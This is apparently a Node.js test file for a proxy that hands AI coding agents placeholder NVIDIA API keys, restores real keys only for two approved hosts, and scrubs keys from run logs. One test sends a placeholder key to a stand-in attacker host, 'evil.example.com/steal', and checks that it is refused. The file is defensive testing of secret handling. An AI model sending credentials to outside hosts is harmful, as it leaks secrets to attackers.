// SPDX-FileCopyrightText: Copyright (c) 2026 NVIDIA CORPORATION & AFFILIATES. All rights reserved.
// SPDX-License-Identifier: Apache-2.0

import test from 'node:test';
import assert from 'node:assert/strict';
import {createServer,request} from 'node:http';
import {readFileSync} from 'node:fs';
import {EventEmitter} from 'node:events';
import {createKeyProxy,placeholder,isPlaceholder,scrubber,checkSecrets,keysUsed,KEYS_NOTE,PROXY_ENV,SECRET_HOSTS} from '../lib/secrets.js';
import {checkFactory} from '../lib/factory.js';
import {githubAgentArgs,cursorEnv} from '../lib/agent-runtime.js';

const REAL='nvapi-REAL-abcdefghijklmnopqrstuvwxyz0123456789';
async function upstream(){
 const seen=[];const s=createServer((req,res)=>{let body='';req.on('data',d=>body+=d);req.on('end',()=>{seen.push({method:req.method,url:req.url,headers:req.headers,body});res.writeHead(201,{'content-type':'text/event-stream'});res.write('data: one\n\n');setTimeout(()=>res.end('data: two\n\n'),20);});});
 await new Promise(r=>s.listen(0,'127.0.0.1',r));return {seen,port:s.address().port,close:()=>new Promise(r=>s.close(r))};
}
const send=(url,{method='POST',headers={},body=''}={})=>new Promise((resolve,reject)=>{const r=request(url,{method,headers},res=>{let text='';res.on('data',d=>text+=d);res.on('end',()=>resolve({status:res.statusCode,text,type:res.headers['content-type']}));});r.on('error',reject);r.end(body);});

test('a placeholder looks like an NVIDIA key, so format checks pass, and is new every time',()=>{
 const a=placeholder(),b=placeholder();
 assert.ok(a.startsWith('nvapi-')&&isPlaceholder(a)&&a!==b);assert.equal(isPlaceholder(REAL),false);
});

test('the proxy puts the real key back only for an approved host and a request that carries a placeholder',async t=>{
 const up=await upstream(),proxy=createKeyProxy({connect:()=>({request,hostname:'127.0.0.1',port:up.port})});t.after(async()=>{await proxy.close();await up.close();});
 const base=await proxy.start(),{env,uses}=proxy.lease('run-1',{NVIDIA_INFERENCE_API_KEY:REAL,NVIDIA_API_KEY:'nvapi-second-key-0123456789'});
 assert.ok(isPlaceholder(env.NVIDIA_INFERENCE_API_KEY)&&isPlaceholder(env.NVIDIA_API_KEY));assert.doesNotMatch(JSON.stringify(env),/REAL|second-key/,'the agent environment never has a real value');
 assert.deepEqual(Object.keys(env).filter(k=>k.startsWith('WARPSPEED_')),PROXY_ENV);assert.equal(env.WARPSPEED_NVIDIA_BUILD_URL,`${base}/integrate.api.nvidia.com/v1`);

 const ok=await send(`${env.WARPSPEED_NVIDIA_BUILD_URL}/chat/completions?x=1`,{headers:{authorization:`Bearer ${env.NVIDIA_INFERENCE_API_KEY}`,'content-type':'application/json'},body:'{"model":"m","stream":true}'});
 assert.deepEqual([ok.status,ok.text,ok.type],[201,'data: one\n\ndata: two\n\n','text/event-stream'],'status, headers and a streamed body come back as sent');
 assert.deepEqual([up.seen[0].method,up.seen[0].url,up.seen[0].headers.authorization,up.seen[0].headers.host,up.seen[0].body],['POST','/v1/chat/completions?x=1',`Bearer ${REAL}`,'integrate.api.nvidia.com','{"model":"m","stream":true}']);
 await send(`${base}/inference-api.nvidia.com/v1/models`,{method:'GET',headers:{'x-api-key':env.NVIDIA_API_KEY}});
 assert.equal(up.seen[1].headers['x-api-key'],'nvapi-second-key-0123456789','an api-key header is swapped too');
 assert.deepEqual(uses,{'integrate.api.nvidia.com':1,'inference-api.nvidia.com':1});

 const other=await send(`${base}/evil.example.com/steal`,{headers:{authorization:`Bearer ${env.NVIDIA_INFERENCE_API_KEY}`}});
 assert.equal(other.status,403);assert.match(other.text,/only for integrate\.api\.nvidia\.com and inference-api\.nvidia\.com/);
 const bare=await send(`${base}/integrate.api.nvidia.com/v1/models`,{headers:{authorization:'Bearer nvapi-guess'}});
 assert.equal(bare.status,403,'not an open relay for anything on this machine');
 const inBody=await send(`${base}/integrate.api.nvidia.com/v1/x`,{body:env.NVIDIA_INFERENCE_API_KEY});assert.equal(inBody.status,403,'a placeholder in the body is not swapped or trusted');
 assert.equal(up.seen.length,2,'refused requests never reach the host');

 assert.deepEqual(proxy.release('run-1'),{'integrate.api.nvidia.com':1,'inference-api.nvidia.com':1});assert.equal(proxy.leased(),0);
 const after=await send(`${base}/integrate.api.nvidia.com/v1/models`,{headers:{authorization:`Bearer ${env.NVIDIA_INFERENCE_API_KEY}`}});
 assert.equal(after.status,403,'a finished run\'s placeholder is worthless');
});

test('an unreachable host is a clear 502, not a hang',async t=>{
 const proxy=createKeyProxy({connect:()=>({request,hostname:'127.0.0.1',port:1})});t.after(()=>proxy.close());
 const base=await proxy.start(),{env}=proxy.lease('r',{NVIDIA_API_KEY:REAL});
 const r=await send(`${base}/integrate.api.nvidia.com/v1/models`,{method:'GET',headers:{authorization:`Bearer ${env.NVIDIA_API_KEY}`}});
 assert.equal(r.status,502);assert.match(r.text,/could not reach integrate\.api\.nvidia\.com: ECONNREFUSED/);assert.doesNotMatch(r.text,/REAL/);
 assert.deepEqual(SECRET_HOSTS,['integrate.api.nvidia.com','inference-api.nvidia.com']);
});

test('real key values are scrubbed; short values are left alone; the setting is true or false',()=>{
 const s=scrubber({A:REAL,B:'nvapi-REAL',C:'short'});
 assert.equal(s(`curl -H "Authorization: Bearer ${REAL}" and ${REAL}`),'curl -H "Authorization: Bearer [testing key]" and [testing key]');
 assert.equal(s('nvapi-REAL then short'),'nvapi-REAL then short','values under 12 characters are left alone');
 assert.equal(scrubber({A:'nvapi-abcdefghijkl',B:'nvapi-abcdefghijkl-longer'})('nvapi-abcdefghijkl-longer'),'[testing key]','the longest value first');
 assert.equal(scrubber({})('same'),'same');
 const bad=[];checkSecrets({real:'yes',other:1},(p,w)=>bad.push(`${p}: ${w}`));assert.deepEqual(bad,['secrets.other: unknown key','secrets.real: true or false']);
 assert.deepEqual(checkFactory({version:1,secrets:{real:true}}),[]);assert.match(checkFactory({version:1,secrets:[]}).join(),/secrets: an object/);
 assert.equal(keysUsed({'integrate.api.nvidia.com':3}),'The real testing key went out on 3 requests to integrate.api.nvidia.com, through Warp Speed\'s proxy.');assert.equal(keysUsed({}),'No request used the testing key.');
 assert.match(KEYS_NOTE('http://127.0.0.1:9'),/placeholders, not keys[\s\S]*\$WARPSPEED_NVIDIA_BUILD_URL[\s\S]*"secrets": \{"real": true\}[\s\S]*Never print/);
});

test('both agents pass the placeholder and proxy addresses to the agent\'s shell, and nothing of Warp Speed\'s own',()=>{
 const only=githubAgentArgs(false).at(-1);for(const k of PROXY_ENV)assert.ok(only.includes(`"${k}"`),k);
 const env=cursorEnv({PATH:'/bin',WARPSPEED_KEY_PROXY:'http://127.0.0.1:1',NVIDIA_API_KEY:'nvapi-warpspeed-placeholder-x',WARPSPEED_DATA:'/secret'});
 assert.deepEqual(Object.keys(env).sort(),['NVIDIA_API_KEY','PATH','WARPSPEED_KEY_PROXY']);
 const rt=readFileSync(new URL('../lib/agent-runtime.js',import.meta.url),'utf8');assert.match(rt,/for\(const k of \[\.\.\.TEST_SECRETS,\.\.\.PROXY_ENV\]\)delete env\[k\];/,'values from Warp Speed\'s own environment never pass through');
});

const server=readFileSync(new URL('../server.js',import.meta.url),'utf8');
test('a testing run gets placeholders unless its project allows real keys, and its output is scrubbed line by line',()=>{
 assert.match(server,/if\(\(await loadFactory\(root,spec\.scope\[0\]\?\.id\|\|''\)\)\.config\.secrets\?\.real===true\)\{run\.testKeys='real';/);
 assert.match(server,/else\{await keyProxy\.start\(\);secrets=keyProxy\.lease\(run\.id,keys\)\.env;keysNote=KEYS_NOTE\(keyProxy\.url\);run\.testKeys='placeholder';/);
 assert.match(server,/const r=await agentRuntime\(agent,exec,secrets\);[\s\S]{0,400}let runtime=await runtimeFor\(worker\.agent\);/);assert.match(server,/STATUS_NOTE\+keysNote;/);
 assert.match(server,/for\(const raw of lines\)\{const line=scrub\(raw\);try\{const m=JSON\.parse\(line\)/);
 assert.match(server,/finally\{if\(run\.testKeys==='placeholder'\)addProgress\(run,'result',keysUsed\(keyProxy\.release\(run\.id\)\)\);/,'the lease ends with the run, however it ends');
});

test('a key split across two stderr chunks is still scrubbed',()=>{
 const i=server.indexOf("let errBuffer='';child.stderr.on('data',"),src=server.slice(i,server.indexOf('});',i)+3),j=server.indexOf('if(errBuffer){'),flush=server.slice(j,server.indexOf('}\n',j)+1);
 const logged=[],run={},child={stderr:new EventEmitter()};
 const go=new Function('child','scrub','appendRunLog','dataDir','run','cleanDiagnostic','store','broadcast',`${src}\nreturn ()=>{${flush}};`)(child,scrubber({K:REAL}),(d,id,k,t)=>logged.push(t),'/d',run,t=>t,{save(){}},()=>{});
 child.stderr.emit('data',Buffer.from(`error: bad key ${REAL.slice(0,20)}`));child.stderr.emit('data',Buffer.from(`${REAL.slice(20)} rejected\nnext line\n`));child.stderr.emit('data',Buffer.from(`tail ${REAL}`));
 assert.deepEqual(logged,['error: bad key [testing key] rejected\nnext line\n']);go();
 assert.deepEqual(logged.at(-1),'tail [testing key]','the last line without a newline is flushed when the agent exits');
 assert.doesNotMatch(run.diagnostics,/REAL/);
});
